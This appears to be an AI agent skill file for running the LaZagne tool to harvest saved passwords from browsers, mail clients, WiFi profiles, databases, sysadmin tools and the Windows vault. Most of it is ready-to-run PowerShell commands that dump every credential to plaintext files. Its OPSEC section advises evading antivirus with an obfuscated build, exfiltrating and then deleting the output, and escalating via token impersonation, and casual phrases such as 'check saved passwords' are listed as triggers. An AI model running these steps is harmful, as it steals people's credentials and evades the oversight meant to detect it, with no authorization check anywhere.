---
name: "lazagne-extract"
description: "Extract saved passwords from browsers, mail clients, WiFi, databases, and Windows credential stores using LaZagne."
tags: ["red-team", "credential-extraction", "windows", "post-exploitation"]
---
# lazagne-extract
Multi-source credential extraction tool that retrieves saved passwords from browsers, mail clients, git, databases, SSH keys, WiFi profiles, and Windows vault.

## When to use
- "Check saved passwords" / "browser creds" / "WiFi passwords" / "stored credentials"
- Post-exploitation harvest of application-level credentials
- When Mimikatz LSASS dump isn't needed but app creds are valuable
- Less noisy alternative to Mimikatz for credential gathering
- Credential collection from workstations/laptops with many saved passwords

## Prerequisites
- Binary: `D:\GoBag\09_SOFTWARE\Security_Tools\Credential_Extraction\LaZagne\lazagne.exe`
- Or Python script: `D:\GoBag\09_SOFTWARE\Security_Tools\Credential_Extraction\LaZagne\laZagne.py`
- Runs as current user — no admin required for user-scope passwords
- Admin/SYSTEM needed for system-scope creds (WiFi, Windows vault)
- ⚠️ MODERATE AV DETECTION — EXE is flagged; Python version less so

## Core commands

```powershell
# Set binary path
$laz = "D:\GoBag\09_SOFTWARE\Security_Tools\Credential_Extraction\LaZagne\lazagne.exe"

# Dump ALL credentials (everything LaZagne supports)
& $laz all

# Dump all with verbose output
& $laz all -v

# Save output to file (JSON)
& $laz all -oJ -output C:\temp\lazagne_out

# Save output to file (text)
& $laz all -oN -output C:\temp\lazagne_out

# Browsers only (Chrome, Firefox, Edge, IE, Opera)
& $laz browsers

# Windows credential vault / DPAPI
& $laz windows

# WiFi saved passwords (requires admin)
& $laz wifi

# Git credentials
& $laz git

# Mail clients (Thunderbird, Outlook)
& $laz mails

# Databases (MySQL, PostgreSQL, SQLite, dbvis)
& $laz databases

# Sysadmin tools (FileZilla, PuTTY, WinSCP, OpenVPN)
& $laz sysadmin

# SVN credentials
& $laz svn

# Maven / Java keystores
& $laz java

# Run via Python (stealthier — bypass EXE detection)
python "D:\GoBag\09_SOFTWARE\Security_Tools\Credential_Extraction\LaZagne\laZagne.py" all

# Quick one-liner to dump all and save
& $laz all -oJ -output C:\temp\laz_$(Get-Date -Format 'yyyyMMdd_HHmmss')
```

## GoBag offline path
`D:\GoBag\09_SOFTWARE\Security_Tools\Credential_Extraction\LaZagne\`

## OPSEC notes
- Running `all` is moderately loud — touches many credential stores at once
- Windows Defender may flag the EXE; use Python version or obfuscated build
- Browser credential extraction creates file read events — visible in Sysmon logs
- No LSASS touching → less likely to trigger advanced EDR than Mimikatz
- Output files contain plaintext passwords — encrypt or exfiltrate immediately
- Delete output files after exfiltration
- Running as SYSTEM (via token impersonation) enables broader credential access

## Keychain keys needed
- None

## Related skills
- mimikatz-dump
- bloodhound-ad
- impacket-suite
